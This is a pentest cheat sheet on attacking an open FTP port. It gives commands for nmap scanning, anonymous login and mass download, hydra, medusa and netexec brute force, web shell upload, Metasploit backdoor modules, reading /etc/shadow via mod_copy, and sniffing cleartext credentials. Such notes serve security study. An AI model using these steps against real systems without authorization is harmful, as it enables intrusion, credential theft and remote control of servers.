# 📁 Port 21 — FTP is Open

> FTP (File Transfer Protocol) — often allows anonymous access or has weak credentials.

---

## Step 1: Nmap Scripts
```bash
nmap -sC -sV -p21 <TARGET>
nmap --script ftp-anon,ftp-bounce,ftp-syst,ftp-vsftpd-backdoor,ftp-proftpd-backdoor -p21 <TARGET>
```

## Step 2: Check Anonymous Login
```bash
ftp <TARGET>
# Username: anonymous
# Password: (blank)
```

If anonymous login works:
```bash
# List everything
ls -la
# Download all files
mget *
# Check for hidden files
ls -la .
# Look for backup files, configs, credentials
```

## Step 3: Brute Force Credentials
```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://<TARGET>
medusa -h <TARGET> -U users.txt -P passwords.txt -M ftp
netexec ftp <TARGET> -u users.txt -p passwords.txt
```

## Step 4: Upload a Shell (if writable)
```bash
# Check if you can upload
ftp <TARGET>
put shell.aspx
put shell.php
```
If the FTP directory is also served by a web server (port 80), you can upload a web shell and trigger it via HTTP.

## Step 5: Known Exploits
| Version | Exploit |
|---------|---------|
| vsftpd 2.3.4 | Backdoor → `exploit/unix/ftp/vsftpd_234_backdoor` |
| ProFTPD 1.3.5 | `exploit/unix/ftp/proftpd_133c_backdoor` |
| ProFTPD mod_copy | Copy files without auth → read `/etc/shadow` |

## Step 6: Sniff Credentials
FTP sends credentials in cleartext. If you can sniff traffic:
```bash
tcpdump -i eth0 port 21 -A
```

> 📖 **Detailed notes:** [[FTP|Pentest-Notes-Protocols-And-Services-Port-21-Or-Ftp]]
